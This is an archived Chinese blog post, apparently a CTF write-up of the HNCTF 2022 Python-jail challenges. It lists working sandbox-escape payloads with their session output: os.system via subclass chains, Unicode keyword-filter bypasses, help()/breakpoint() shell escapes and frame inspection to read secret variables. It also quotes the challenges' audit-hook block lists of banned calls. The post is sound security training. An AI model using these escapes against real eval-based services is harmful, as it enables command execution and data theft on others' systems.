---
title: 【PyJail】HNCTF Jail All In One
author: woodwhale
blog_name: WoodWhale's Blog
blog_url: https://www.woodwhale.cn/
source_url: https://www.woodwhale.cn/hnctfj-ail-all-in-one
published_at: '2022-11-03'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: pyjail intro...
license: 版权归原作者所有
content_hash: sha256:a48bb06e35fdaf1875bad66b70711382ca1dc01d816ddfafdbaedc3877ca49bb
---

> **原文标题**：【PyJail】HNCTF Jail All In One
> **作者 / 博客**：woodwhale（[WoodWhale's Blog](https://www.woodwhale.cn/)）
> **原文链接**：<https://www.woodwhale.cn/hnctfj-ail-all-in-one>
> **发布日期**：2022-11-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# HNCTF Jail All In One

## 前言

这个前言是2022年末补上的，原因是现在各大赛事或多或少都会出现一些pyjail的题目，非常感谢空白爷在今年的HNCTF让我大开眼界也让我进入了r3这个大组织。

在最近的pwnhub冬季赛上，misc类型出现了一道Python的/proc/self/mem attack，通过f.seek()来修改内存注入shellcode。

最后，由于Python3中的unicode特性，所以很常见unicode碰撞的题目，这里写下一个简短的脚本来获取一些常用的碰撞unicode

```python
from unicodedata import normalize
from string import ascii_lowercase
from collections import defaultdict

lst = list(ascii_lowercase)
dic = defaultdict(list)
for char in lst:
    for i in range(0x110000):
        if normalize("NFKC", chr(i)) == char:
            dic[char].append(chr(i))
        if len(dic[char]) > 9:
            break
print(dic)
```

接下来就是HNCTF所有的Pyjail的WP分享时间，个人写的比较简短，有不懂的可以联系我。由于我也只在这个站点的个人博客中分享了这篇文章，所以看到的都是有缘人！

## [Week1]python2 input(JAIL)

典中典py2

```python
__import__("os").system("cat flag")
```

```bash
woodwhale@win10  C:\ -> nc 43.143.7.97 28646

              _   _      ___        ___    _____             _    _ _
             | | | |    / _ \      |__ \  |_   _|           | |  | | |
  _ __  _   _| |_| |__ | | | |_ __    ) |   | |  _ __  _ __ | |  | | |_
 | '_ \| | | | __| '_ \| | | | '_ \  / /    | | | '_ \| '_ \| |  | | __|
 | |_) | |_| | |_| | | | |_| | | | |/ /_   _| |_| | | | |_) | |__| | |_
 | .__/ \__, |\__|_| |_|\___/|_| |_|____| |_____|_| |_| .__/ \____/ \__|
 | |     __/ |                                        | |
 |_|    |___/                                         |_|

Welcome to the python jail
But this program will repeat your messages
> __import__("os").system("cat flag")
flag=NSSCTF{5ce99ba2-4622-4c35-be29-83cd252e681d}
0
```

## [Week1]calc_jail_beginner(JAIL)

一把梭

```python
open("flag").read()
```

```bash
woodwhale@win10  C:\ -> nc 43.143.7.97 28854

  _     ______      _                              _       _ _
 | |   |  ____|    (_)                            | |     (_) |
 | |__ | |__   __ _ _ _ __  _ __   ___ _ __       | | __ _ _| |
 | '_ \|  __| / _` | | '_ \| '_ \ / _ \ '__|  _   | |/ _` | | |
 | |_) | |___| (_| | | | | | | | |  __/ |    | |__| | (_| | | |
 |_.__/|______\__, |_|_| |_|_| |_|\___|_|     \____/ \__,_|_|_|
               __/ |
              |___/

Welcome to the python jail
Let's have an beginner jail of calc
Enter your expression and I will evaluate it for you.
> open("flag").read()
Answer: flag=NSSCTF{1c738cd1-51f3-4805-bcbb-505f2ea2231e}
```

## [Week1]calc_jail_beginner_level1

过滤了部分字符，使用chr拼接flag

```python
open(chr(102)+chr(108)+chr(97)+chr(103)).read()
```

```bash
woodwhale@win10  C:\ -> nc 43.143.7.97 28597

  _                _                           _       _ _   _                _ __
 | |              (_)                         (_)     (_) | | |              | /_ |
 | |__   ___  __ _ _ _ __  _ __   ___ _ __     _  __ _ _| | | | _____   _____| || |
 | '_ \ / _ \/ _` | | '_ \| '_ \ / _ \ '__|   | |/ _` | | | | |/ _ \ \ / / _ \ || |
 | |_) |  __/ (_| | | | | | | | |  __/ |      | | (_| | | | | |  __/\ V /  __/ || |
 |_.__/ \___|\__, |_|_| |_|_| |_|\___|_|      | |\__,_|_|_| |_|\___| \_/ \___|_||_|
              __/ |                          _/ |
             |___/                          |__/

Welcome to the python jail
Let's have an beginner jail of calc
Enter your expression and I will evaluate it for you.
> open(chr(102)+chr(108)+chr(97)+chr(103)).read()
Answer: flag=NSSCTF{297b5f3c-f733-4bcf-9db6-dfae8eb92451}
```

## [Week1]calc_jail_beginner_level2

这题我是非预期出来的

限制了输入的字符长度为`13`

我的payload

```python
eval(input())
```

这样就可以不限制输入并且执行了

```bash
woodwhale@win10  C:\ -> nc 43.143.7.97 28768

  _                _                           _       _ _   _                _ ___
 | |              (_)                         (_)     (_) | | |              | |__ \
 | |__   ___  __ _ _ _ __  _ __   ___ _ __     _  __ _ _| | | | _____   _____| |  ) |
 | '_ \ / _ \/ _` | | '_ \| '_ \ / _ \ '__|   | |/ _` | | | | |/ _ \ \ / / _ \ | / /
 | |_) |  __/ (_| | | | | | | | |  __/ |      | | (_| | | | | |  __/\ V /  __/ |/ /_
 |_.__/ \___|\__, |_|_| |_|_| |_|\___|_|      | |\__,_|_|_| |_|\___| \_/ \___|_|____|
              __/ |                          _/ |
             |___/                          |__/

Welcome to the python jail
Let's have an beginner jail of calc
Enter your expression and I will evaluate it for you.
> eval(input())
print(open("flag").read())
flag=NSSCTF{1c96fd89-85f5-4525-b8e9-d6e08d0b0daa}

Answer: None
```

## [Week1]calc_jail_beginner_level2.5(JAIL)

2.5把level2的非预期修了，但没完全修，ban了`eval、input、exec`这几个字符，但是python存在unicode的注入，所以直接调用level2的payload改个unicode就完事了

```python
𝓮val(inp𝓾t())
```

但是传输带有unicode的payload，我win10上的nc是无法输入的，于是我就用了pwntools

```python
from pwn import *

io = remote("43.143.7.97",28437)
io.sendlineafter("Enter your expression and I will evaluate it for you.","𝓮val(inp𝓾t())")
io.interactive()
```

```bash
[*] Switching to interactive mode

> $ open("flag").read()
Answer: flag=NSSCTF{5438df21-3c5d-4d14-a3dd-3b7fe0e19105}
```

写完了和空白爷交流才知道，还有一个叫作`breakpoint()` 的调试函数，进去就可以执行其他的命令咯

```python
breakpoint()
```

```bash
woodwhale@ubun ❯ nc 43.143.7.97 28437

  _                _                           _       _ _ _                _ ___    _____
 | |              (_)                         (_)     (_) | |              | |__ \  | ____|
 | |__   ___  __ _ _ _ __  _ __   ___ _ __     _  __ _ _| | | _____   _____| |  ) | | |__
 | '_ \ / _ \/ _` | | '_ \| '_ \ / _ \ '__|   | |/ _` | | | |/ _ \ \ / / _ \ | / /  |___ \
 | |_) |  __/ (_| | | | | | | | |  __/ |      | | (_| | | | |  __/\ V /  __/ |/ /_ _ ___) |
 |_.__/ \___|\__, |_|_| |_|_| |_|\___|_|      | |\__,_|_|_|_|\___| \_/ \___|_|____(_)____/
              __/ |                          _/ |
             |___/                          |__/

Welcome to the python jail
Let's have an beginner jail of calc
Enter your expression and I will evaluate it for you.
> breakpoint()
--Return--
> <string>(1)<module>()->None
(Pdb) open("flag").read()
'flag=NSSCTF{5438df21-3c5d-4d14-a3dd-3b7fe0e19105}\n'
(Pdb)
```

## [Week1]calc_jail_beginner_level3

限制了长度为7，那么肯定有什么非常简短的函数调用可以执行shell或者io

谷歌发现了一个文章 [Python eval 利用技巧](https://shellcodes.org/Hacking/Python%20eval%E5%88%A9%E7%94%A8%E6%8A%80%E5%B7%A7.html) 提到`help()`方法会执行more这个程序，然后就可以执行shell了

```python
help()
```

```bash
help> sys
Help on built-in module sys:

NAME
    sys

MODULE REFERENCE
    https://docs.python.org/3.8/library/sys

    The following documentation is automatically generated from the Python
    source files.  It may be incomplete, incorrect or include features that
    are considered implementation detail and may vary between Python
    implementations.  When in doubt, consult the module reference at the
    location listed above.

DESCRIPTION
    This module provides access to some objects used or maintained by the
    interpreter and to functions that interact strongly with the interpreter.

    Dynamic objects:

    argv -- command line arguments; argv[0] is the script pathname if known
    path -- module search path; path[0] is the script directory, else ''
    modules -- dictionary of loaded modules
--More--#! cat flag
! cat flag
flag=NSSCTF{f8407110-e964-4b5a-ae2a-edba93866c80}
------------------------
--More--
```

## [WEEK2]calc_jail_beginner_level4(JAIL)

因为chr被ban了，所以字符串构造就换一种方式，使用bytes([]).decode()

payload为`open("flag").read()`

```python
open((bytes([102])+bytes([108])+bytes([97])+bytes([103])).decode()).read()
```

```bash
woodwhale@win10  C:\ -> nc 1.14.71.254 28778

  _                _                           _       _ _   _                _ _  _
 | |              (_)                         (_)     (_) | | |              | | || |
 | |__   ___  __ _ _ _ __  _ __   ___ _ __     _  __ _ _| | | | _____   _____| | || |_
 | '_ \ / _ \/ _` | | '_ \| '_ \ / _ \ '__|   | |/ _` | | | | |/ _ \ \ / / _ \ |__   _|
 | |_) |  __/ (_| | | | | | | | |  __/ |      | | (_| | | | | |  __/\ V /  __/ |  | |
 |_.__/ \___|\__, |_|_| |_|_| |_|\___|_|      | |\__,_|_|_| |_|\___| \_/ \___|_|  |_|
              __/ |                          _/ |
             |___/                          |__/

Welcome to the python jail
Let's have an beginner jail of calc
Enter your expression and I will evaluate it for you.
> open((bytes([102])+bytes([108])+bytes([97])+bytes([103])).decode()).read()
Answer: flag=NSSCTF{73995f5e-ce26-4587-adb2-934f36685f5f}
```

## [WEEK2]calc_jail_beginner_level4.0.5(JAIL)

> Banned **loader**,**import**,compile,eval,exec,chr,input,locals,globals and `,",' Good luck!

仍然选择使用bytes([]).decode()的形式

最终的payload是`system("cat flag")`

```python
[].__class__.__mro__[-1].__subclasses__()[-4].__init__.__globals__[(bytes([115])+bytes([121])+bytes([115])+bytes([116])+bytes([101])+bytes([109])).decode()]((bytes([99])+bytes([97])+bytes([116])+bytes([32])+bytes([102])+bytes([108])+bytes([97])+bytes([103])).decode())
```

```bash
woodwhale@win10  C:\ -> nc 1.14.71.254 28200

  _                _                           _       _ _   _                _ _  _    ___   _____
 | |              (_)                         (_)     (_) | | |              | | || |  / _ \ | ____|
 | |__   ___  __ _ _ _ __  _ __   ___ _ __     _  __ _ _| | | | _____   _____| | || |_| | | || |__
 | '_ \ / _ \/ _` | | '_ \| '_ \ / _ \ '__|   | |/ _` | | | | |/ _ \ \ / / _ \ |__   _| | | ||___ \
 | |_) |  __/ (_| | | | | | | | |  __/ |      | | (_| | | | | |  __/\ V /  __/ |  | |_| |_| | ___) |
 |_.__/ \___|\__, |_|_| |_|_| |_|\___|_|      | |\__,_|_|_| |_|\___| \_/ \___|_|  |_(_)\___(_)____/
              __/ |                          _/ |
             |___/                          |__/

Welcome to the python jail
Let's have an beginner jail of calc
Enter your expression and I will evaluate it for you.
Banned __loader__,__import__,compile,eval,exec,chr,input,locals,globals and `,",' Good luck!
> [].__class__.__mro__[-1].__subclasses__()[-4].__init__.__globals__[(bytes([115])+bytes([121])+bytes([115])+bytes([116])+bytes([101])+bytes([109])).decode()]((bytes([99])+bytes([97])+bytes([116])+bytes([32])+bytes([102])+bytes([108])+bytes([97])+bytes([103])).decode())
flag=NSSCTF{4c092847-3524-47dc-831c-505fb19c0f1c}
Answer: 0
```

## [WEEK2]calc_jail_beginner_level4.1(JAIL)

> Banned **loader**,**import**,compile,eval,exec,chr,input,locals,globals,bytes and `,",' Good luck!

ban了bytes ，那么得换一个方法获取bytes，由于之前做的那个侧信道，一下子就想到了用type来获取bytes类

慢慢来，这题flag不叫flag，得rce执行ls查看文件名，也很简单

申明一下关系先：

```python
bytes = type(str(1).encode())
"system" == (type(str(1).encode())([115])+type(str(1).encode())([121])+type(str(1).encode())([115])+type(str(1).encode())([116])+type(str(1).encode())([101])+type(str(1).encode())([109])).decode()

<class 'os._wrap_close'> == [].__class__.__mro__[-1].__subclasses__()[-4]

# 执行system(???)
[].__class__.__mro__[-1].__subclasses__()[-4].__init__.__globals__[(type(str(1).encode())([115])+type(str(1).encode())([121])+type(str(1).encode())([115])+type(str(1).encode())([116])+type(str(1).encode())([101])+type(str(1).encode())([109])).decode()](???)
```

这下同理反抽就可以执行system("ls")然后cat flag了

```bash
woodwhale@win10  C:\ -> nc 1.14.71.254 28025

  _                _                           _       _ _   _                _ _  _  __
 | |              (_)                         (_)     (_) | | |              | | || |/_ |
 | |__   ___  __ _ _ _ __  _ __   ___ _ __     _  __ _ _| | | | _____   _____| | || |_| |
 | '_ \ / _ \/ _` | | '_ \| '_ \ / _ \ '__|   | |/ _` | | | | |/ _ \ \ / / _ \ |__   _| |
 | |_) |  __/ (_| | | | | | | | |  __/ |      | | (_| | | | | |  __/\ V /  __/ |  | |_| |
 |_.__/ \___|\__, |_|_| |_|_| |_|\___|_|      | |\__,_|_|_| |_|\___| \_/ \___|_|  |_(_)_|
              __/ |                          _/ |
             |___/                          |__/

Welcome to the python jail
Let's have an beginner jail of calc
Enter your expression and I will evaluate it for you.
Banned __loader__,__import__,compile,eval,exec,chr,input,locals,globals,bytes and `,",' Good luck!
> [].__class__.__mro__[-1].__subclasses__()[-4].__init__.__globals__[(type(str(1).encode())([115])+type(str(1).encode())([121])+type(str(1).encode())([115])+type(str(1).encode())([116])+type(str(1).encode())([101])+type(str(1).encode())([109])).decode()]((type(str(1).encode())([108])+type(str(1).encode())([115])).decode())
flag_y0u_CaNt_FiNd_mE  server.py
```

这里只展示system("ls")，同理可以cat flag噢（其实是懒得再去复现

## [WEEK2]calc_jail_beginner_level4.2(JAIL)

> Banned **loader**,**import**,compile,eval,exec,chr,input,locals,globals,byte and `,",',+ Good luck!

byte 、加号都被ban了，可以用`__add__`来替换加号，然后也是用上一题的方法去构造system("ls")然后cat flag

这里就不分析了，直接上我的payload吧，如果你懂了上面一题，那么这一题不成问题！

写了个脚本来自动生成字符串

```python
lst = []
for i in "cat flag_y0u_CaNt_FiNd_mE":
    lst.append(f"type(str(1).encode())([{ord(i)}])")

print("("+lst.pop(0),end='')
for i in lst:
    print(f".__add__({i})",end='')

print(").decode()")
```

执行就完事了

```bash
woodwhale@win10  C:\ -> nc 1.14.71.254 28737
  _                _                           _       _ _   _                _ _  _   ___
 | |              (_)                         (_)     (_) | | |              | | || | |__ \
 | |__   ___  __ _ _ _ __  _ __   ___ _ __     _  __ _ _| | | | _____   _____| | || |_   ) |
 | '_ \ / _ \/ _` | | '_ \| '_ \ / _ \ '__|   | |/ _` | | | | |/ _ \ \ / / _ \ |__   _| / /
 | |_) |  __/ (_| | | | | | | | |  __/ |      | | (_| | | | | |  __/\ V /  __/ |  | |_ / /_
 |_.__/ \___|\__, |_|_| |_|_| |_|\___|_|      | |\__,_|_|_| |_|\___| \_/ \___|_|  |_(_)____|
              __/ |                          _/ |
             |___/                          |__/

Welcome to the python jail
Let's have an beginner jail of calc
Enter your expression and I will evaluate it for you.
Banned __loader__,__import__,compile,eval,exec,chr,input,locals,globals,byte and `,",',+ Good luck!
> [].__class__.__mro__[-1].__subclasses__()[-4].__init__.__globals__[(type(str(1).encode())([115]).__add__(type(str(1).encode())([121])).__add__(type(str(1).encode())([115])).__add__(type(str(1).encode())([116])).__add__(type(str(1).encode())([101])).__add__(type(str(1).encode())([109]))).decode()]((type(str(1).encode())([99]).__add__(type(str(1).encode())([97])).__add__(type(str(1).encode())([116])).__add__(type(str(1).encode())([32])).__add__(type(str(1).encode())([102])).__add__(type(str(1).encode())([108])).__add__(type(str(1).encode())([97])).__add__(type(str(1).encode())([103])).__add__(type(str(1).encode())([95])).__add__(type(str(1).encode())([121])).__add__(type(str(1).encode())([48])).__add__(type(str(1).encode())([117])).__add__(type(str(1).encode())([95])).__add__(type(str(1).encode())([67])).__add__(type(str(1).encode())([97])).__add__(type(str(1).encode())([78])).__add__(type(str(1).encode())([116])).__add__(type(str(1).encode())([95])).__add__(type(str(1).encode())([70])).__add__(type(str(1).encode())([105])).__add__(type(str(1).encode())([78])).__add__(type(str(1).encode())([100])).__add__(type(str(1).encode())([95])).__add__(type(str(1).encode())([109])).__add__(type(str(1).encode())([69]))).decode())
flag=NSSCTF{c5376f46-ca57-4d2f-96ec-77b24a3e8483}
Answer: 0
```

## [WEEK2]calc_jail_beginner_level4.3(JAIL)

ban了type，但是又学到了一招`list(dict(system=114514))[0]`可以获取`system`这个字符串

直接执行`system(sh)`

```python
[].__class__.__mro__[-1].__subclasses__()[-4].__init__.__globals__[list(dict(system=1))[0]](list(dict(sh=1))[0])
```

然后就进入了shell，可以为所欲为了

## [WEEK2]calc_jail_beginner_level5(JAIL)

盲pwn

但是这题太非预期了，可以直接open然后read

```python
open("flag").read()
```

```bash
woodwhale@win10 C:\ -> nc 1.14.71.254 28190

  _                _                           _       _ _ _                _ _____
 | |              (_)                         (_)     (_) | |              | | ____|
 | |__   ___  __ _ _ _ __  _ __   ___ _ __     _  __ _ _| | | _____   _____| | |__
 | '_ \ / _ \/ _` | | '_ \| '_ \ / _ \ '__|   | |/ _` | | | |/ _ \ \ / / _ \ |___ \
 | |_) |  __/ (_| | | | | | | | |  __/ |      | | (_| | | | |  __/\ V /  __/ |___) |
 |_.__/ \___|\__, |_|_| |_|_| |_|\___|_|      | |\__,_|_|_|_|\___| \_/ \___|_|____/
              __/ |                          _/ |
             |___/                          |__/

It's so easy challenge!
Seems flag into the dir()
> open("flag").read()
'flag=NSSCTF{905f2c59-aaa3-4e17-9431-7a2f87280f53}\n'
```

直接用open read把源码啪啦下来

```python
#It's an challenge for jaillevel5 let's read your flag!
import load_flag

flag = load_flag.get_flag()

def main():
    WELCOME = '''
  _                _                           _       _ _ _                _ _____
 | |              (_)                         (_)     (_) | |              | | ____|
 | |__   ___  __ _ _ _ __  _ __   ___ _ __     _  __ _ _| | | _____   _____| | |__
 | '_ \ / _ \/ _` | | '_ \| '_ \ / _ \ '__|   | |/ _` | | | |/ _ \ \ / / _ \ |___ \
 | |_) |  __/ (_| | | | | | | | |  __/ |      | | (_| | | | |  __/\ V /  __/ |___) |
 |_.__/ \___|\__, |_|_| |_|_| |_|\___|_|      | |\__,_|_|_|_|\___| \_/ \___|_|____/
              __/ |                          _/ |
             |___/                          |__/

'''
    print(WELCOME)
    print("It's so easy challenge!")
    print("Seems flag into the dir()")
    repl()

def repl():
    my_global_dict = dict()
    my_global_dict['my_flag'] = flag
    input_code = input("> ")
    complie_code = compile(input_code, '<string>', 'single')
    exec(complie_code, my_global_dict)

if __name__ == '__main__':
    main()
```

发现调用了一个`load_flag`

```python
class secert_flag(str):
    def __repr__(self) -> str:
        return "DELETED"
    def __str__(self) -> str:
        return "DELETED"

class flag_level5:
    def __init__(self, flag: str):
        setattr(self, 'flag_level5', secert_flag(flag))

def get_flag():
    with open('flag') as f:
        return flag_level5(f.read())
```

正常思路可能是调用`get_flag`方法，或者是去对`my_flag`进行处理

## [WEEK2]calc_jail_beginner_level5.1(JAIL）

盲pwn

`__import__`还有`open`都给ban了

根据提示`dir()`

```bash
> dir()
['__builtins__', 'my_flag']
```

看到有个`my_flag`，使用dir跟进

```bash
> dir(my_flag)
['__class__', '__delattr__', '__dict__', '__dir__', '__doc__', '__eq__', '__format__', '__ge__', '__getattribute__', '__gt__', '__hash__', '__init__', '__init_subclass__', '__le__', '__lt__', '__module__', '__ne__', '__new__', '__reduce__', '__reduce_ex__', '__repr__', '__setattr__', '__sizeof__', '__str__', '__subclasshook__', '__weakref__', 'flag_level5']
```

看到一个`flag_level5`

继续用dir跟进

```bash
> dir(my_flag.flag_level5)
['__add__', '__class__', '__contains__', '__delattr__', '__dict__', '__dir__', '__doc__', '__eq__', '__format__', '__ge__', '__getattribute__', '__getitem__', '__getnewargs__', '__gt__', '__hash__', '__init__', '__init_subclass__', '__iter__', '__le__', '__len__', '__lt__', '__mod__', '__module__', '__mul__', '__ne__', '__new__', '__reduce__', '__reduce_ex__', '__repr__', '__rmod__', '__rmul__', '__setattr__', '__sizeof__', '__str__', '__subclasshook__', '__weakref__', 'capitalize', 'casefold', 'center', 'count', 'encode', 'endswith', 'expandtabs', 'find', 'format', 'format_map', 'index', 'isalnum', 'isalpha', 'isascii', 'isdecimal', 'isdigit', 'isidentifier', 'islower', 'isnumeric', 'isprintable', 'isspace', 'istitle', 'isupper', 'join', 'ljust', 'lower', 'lstrip', 'maketrans', 'partition', 'removeprefix', 'removesuffix', 'replace', 'rfind', 'rindex', 'rjust', 'rpartition', 'rsplit', 'rstrip', 'split', 'splitlines', 'startswith', 'strip', 'swapcase', 'title', 'translate', 'upper', 'zfill']
```

发现有encode方法，直接调用梭哈

```bash
> my_flag.flag_level5.encode()
b'flag=NSSCTF{3cce1d9b-c848-4600-85ec-41089157c3bd}\n'
```

## [Week1]lake lake lake

使用`globals()`获取全局的变量

```bash
woodwhale@win10  C:\ -> nc 43.143.7.97 28313

  _       _          _       _          _       _
 | |     | |        | |     | |        | |     | |
 | | __ _| | _____  | | __ _| | _____  | | __ _| | _____
 | |/ _` | |/ / _ \ | |/ _` | |/ / _ \ | |/ _` | |/ / _  | | (_| |   <  __/ | | (_| |   <  __/ | | (_| |   <  __/
 |_|\__,_|_|\_\___| |_|\__,_|_|\_\___| |_|\__,_|_|\_\___|

Now the program has two functions
can you use dockerdoor
1.func
2.backdoor
> 1
>globals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <_frozen_importlib_external.SourceFileLoader object at 0x7f4b78ae8ac0>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, '__file__': '/home/ctf/./server.py', '__cached__': None, 'key_9b1d015375213e21': 'a34af94e88aed5c34fb5ccfe08cd14ab', 'func': <function func at 0x7f4b78c87d90>, 'backdoor': <function backdoor at 0x7f4b78b49fc0>, 'WELCOME': '\n  _       _          _       _          _       _        \n | |     | |        | |     | |        | |     | |       \n | | __ _| | _____  | | __ _| | _____  | | __ _| | _____ \n | |/ _` | |/ / _ \\ | |/ _` | |/ / _ \\ | |/ _` | |/ / _  | | (_| |   <  __/ | | (_| |   <  __/ | | (_| |   <  __/\n |_|\\__,_|_|\\_\\___| |_|\\__,_|_|\\_\\___| |_|\\__,_|_|\\_\\___|

                            \n', 'input_data': '1'}
```

获取key为`a34af94e88aed5c34fb5ccfe08cd14ab`

直接进入backdoor

```bash
woodwhale@win10  C:\ -> nc 43.143.7.97 28313

  _       _          _       _          _       _
 | |     | |        | |     | |        | |     | |
 | | __ _| | _____  | | __ _| | _____  | | __ _| | _____
 | |/ _` | |/ / _ \ | |/ _` | |/ / _ \ | |/ _` | |/ / _  | | (_| |   <  __/ | | (_| |   <  __/ | | (_| |   <  __/
 |_|\__,_|_|\_\___| |_|\__,_|_|\_\___| |_|\__,_|_|\_\___|

Now the program has two functions
can you use dockerdoor
1.func
2.backdoor
> 2
Please enter the admin key
>a34af94e88aed5c34fb5ccfe08cd14ab
>open("flag").read()
flag=NSSCTF{605b3e28-a9f5-47aa-9b02-e7bdb328fee2}
```

## [Week1]l@ke l@ke l@ke(JAIL)

字符长度不超过7

调用help()进入函数，输入`server`查看key

```bash
help> server
Help on module server:

NAME
    server

DESCRIPTION
    #it seems have a backdoor as `lake lake lake`
    #but it seems be limited!
    #can u find the key of it and use the backdoor

FUNCTIONS
    backdoor()

    func()

DATA
    WELCOME = '\n  _         _          _         _          _  ...       ...
    input_data = '1'
    key_9d38ee7f31d6126d = '95c720690c2c83f0982ffba63ff87338'

FILE
    /home/ctf/server.py
```

得到key为`95c720690c2c83f0982ffba63ff87338`，进入backdoor

```bash
woodwhale@win10  C:\ -> nc 43.143.7.97 28033

  _         _          _         _          _         _
 | |  ____ | |        | |  ____ | |        | |  ____ | |
 | | / __ \| | _____  | | / __ \| | _____  | | / __ \| | _____
 | |/ / _` | |/ / _ \ | |/ / _` | |/ / _ \ | |/ / _` | |/ / _  | | | (_| |   <  __/ | | | (_| |   <  __/ | | | (_| |   <  __/
 |_|\ \__,_|_|\_\___| |_|\ \__,_|_|\_\___| |_|\ \__,_|_|\_\___|
     \____/               \____/               \____/

Now the program has two functions
can you use dockerdoor
1.func
2.backdoor
> 2
Please enter the admin key
>95c720690c2c83f0982ffba63ff87338
>open("flag").read()
flag=NSSCTF{0216c3ca-1bef-4c69-a3cc-a7763d02b053}
```

## [WEEK2]laKe laKe laKe(JAIL)

这题又是非预期，原因是没ban `open`

上来就是hook了大部分函数

```python
def my_audit_hook(event, _):
    BALCKED_EVENTS = set({'pty.spawn', 'os.system', 'os.exec', 'os.posix_spawn','os.spawn','subprocess.Popen'})
    if event in BALCKED_EVENTS:
        raise RuntimeError('Operation banned: {}'.format(event))
```

但是没ban `open`

分析关键猜数字的函数

```python
def guesser():
    game_score = 0
    sys.stdout.write('Can u guess the number? between 1 and 9999999999999 > ')
    sys.stdout.flush()
    right_guesser_question_answer = random.randint(1, 9999999999999)
    sys.stdout, sys.stderr, challenge_original_stdout = StringIO(), StringIO(), sys.stdout

    try:
        input_data = eval_func(input(''),{},{})
    except Exception:
        sys.stdout = challenge_original_stdout
        print("Seems not right! please guess it!")
        return game_score
    sys.stdout = challenge_original_stdout

    if input_data == right_guesser_question_answer:
        game_score += 1

    return game_score
```

需要猜出`right_guesser_question_answer`才可以获取flag

同时还给`sys.stdout、sys.seterr`重定向了，调用print无法输出

但是可以通过`__import__("sys").__stdout__.write()`去输入

那么思路就是，读文件，然后输出

我是用的是os.open去打开文件，然后使用os.read去读文件（当然也可以`__import__('io').open("flag").read()`

```python
__import__("sys").__stdout__.write(__import__("os").read(__import__("os").open("flag",__import__("os").O_RDONLY), 0x114).decode())
```

```bash
woodwhale@win10  C:\ -> nc 1.14.71.254 28680

  _       _  __      _       _  __      _       _  __
 | |     | |/ /     | |     | |/ /     | |     | |/ /
 | | __ _| ' / ___  | | __ _| ' / ___  | | __ _| ' / ___
 | |/ _` |  < / _ \ | |/ _` |  < / _ \ | |/ _` |  < / _  | | (_| | . \  __/ | | (_| | . \  __/ | | (_| | . \  __/
 |_|\__,_|_|\_\___| |_|\__,_|_|\_\___| |_|\__,_|_|\_\___|

Welcome to my guesser game!
Can u guess the number? between 1 and 9999999999999 > __import__("sys").__stdout__.write(__import__("os").read(__import__("os").open("flag",__import__("os").O_RDONLY), 0x114).decode())
flag=NSSCTF{3d39494f-209e-417b-900b-3a1e4adedd97}
Guess game end!!!
```

## [WEEK2]lak3 lak3 lak3(JAIL)

非常的绝，上来直接把io、system之类的函数全给hook掉了，还把上一题的open等更多的函数给ban了

```python
def my_audit_hook(event, _):
    BALCKED_EVENTS = set({'pty.spawn', 'os.system', 'os.exec', 'os.posix_spawn','os.spawn','subprocess.Popen','code.__new__','function.__new__','cpython._PySys_ClearAuditHooks','open'})
    if event in BALCKED_EVENTS:
        raise RuntimeError('Operation banned: {}'.format(event))
```

分析代码需要猜对数字才能获取flag

```python
def guesser():
    game_score = 0
    sys.stdout.write('Can u guess the number? between 1 and 9999999999999 > ')
    sys.stdout.flush()
    right_guesser_question_answer = random.randint(1, 9999999999999)
    sys.stdout, sys.stderr, challenge_original_stdout = StringIO(), StringIO(), sys.stdout

    try:
        input_data = eval_func(input(''),{},{})
    except Exception as e:
        sys.stdout = challenge_original_stdout
        print("Seems not right! please guess it!")
        print(e)
        return game_score
    sys.stdout = challenge_original_stdout

    if input_data == right_guesser_question_answer:
        game_score += 1

    return game_score
```

正确的答案存放在`right_guesser_question_answer`中

如何获取该值成了一个问题

翻阅了两个多小时的文档，终于在官方文档找到一个有趣的函数

![image-20221008160057008](./images/01.webp)

可以获取调用栈的帧对象，默认的参数是0，但是在这里如果传入0就会获取eval的调用栈帧

所以我们得deep一层

```python
__import__("sys")._getframe(1)
```

我们用题目测试看看是啥情况

这里有一个小trick，使用`__import__("sys").__stdout__.write`去标准输出，这也是上一个非预期的输出方法

```python
__import__("sys").__stdout__.write(str(__import__('sys')._getframe(1)))
```

```bash
Welcome to my guesser game!
Can u guess the number? between 1 and 9999999999999 > __import__("sys").__stdout__.write(str(__import__('sys')._getframe(1)))
<frame at 0x7fa9776fd590, file '/home/ctf/./server.py', line 31, code guesser>Guess game end!!!
```

这里frame对象指向了`'/home/ctf/./server.py'`这个file，那么直接调用`f_locals`属性查看变量

```python
__import__("sys").__stdout__.write(str(__import__('sys')._getframe(1).f_locals))
```

```bash
Welcome to my guesser game!
Can u guess the number? between 1 and 9999999999999 > __import__("sys").__stdout__.write(str(__import__('sys')._getframe(1).f_locals))
{'game_score': 0, 'right_guesser_question_answer': 1933193371827, 'challenge_original_stdout': <_io.TextIOWrapper name='<stdout>' mode='w' encoding='utf-8'>}Guess game end!!!
```

可以看到获取到了`right_guesser_question_answer`的值

所以最后的payload就是

```python
int(str(__import__('sys')._getframe(1).f_locals["right_guesser_question_answer"]))
```

```bash
Welcome to my guesser game!
Can u guess the number? between 1 and 9999999999999 > int(str(__import__('sys')._getframe(1).f_locals["right_guesser_question_answer"]))
you are really super guesser!!!!
NSSCTF{0a6ff402-5404-466f-a234-71305ae5d465}
```

## [WEEK2]4 byte command

最简单的一题？

看题目应该是限制了4个字符

直接`sh`一把梭

```bash
woodwhale@win10  C:\ -> nc 1.14.71.254 28759

  _                _                           _       _ _   _                _ _  _
 | |              (_)                         (_)     (_) | | |              | | || |
 | |__   ___  __ _ _ _ __  _ __   ___ _ __     _  __ _ _| | | | _____   _____| | || |_
 | '_ \ / _ \/ _` | | '_ \| '_ \ / _ \ '__|   | |/ _` | | | | |/ _ \ \ / / _ \ |__   _|
 | |_) |  __/ (_| | | | | | | | |  __/ |      | | (_| | | | | |  __/\ V /  __/ |  | |
 |_.__/ \___|\__, |_|_| |_|_| |_|\___|_|      | |\__,_|_|_| |_|\___| \_/ \___|_|  |_|
              __/ |                          _/ |
             |___/                          |__/

Welcome to the python jail
Let's have an beginner jail of calc
Enter your expression and I will evaluate it for you.
> sh
sh: 0: can't access tty; job control turned off
$ ls
flag  server.py
$ cat flag
flag=NSSCTF{747a9a12-d7a9-46a9-a92b-001f1da2252a}
$
```

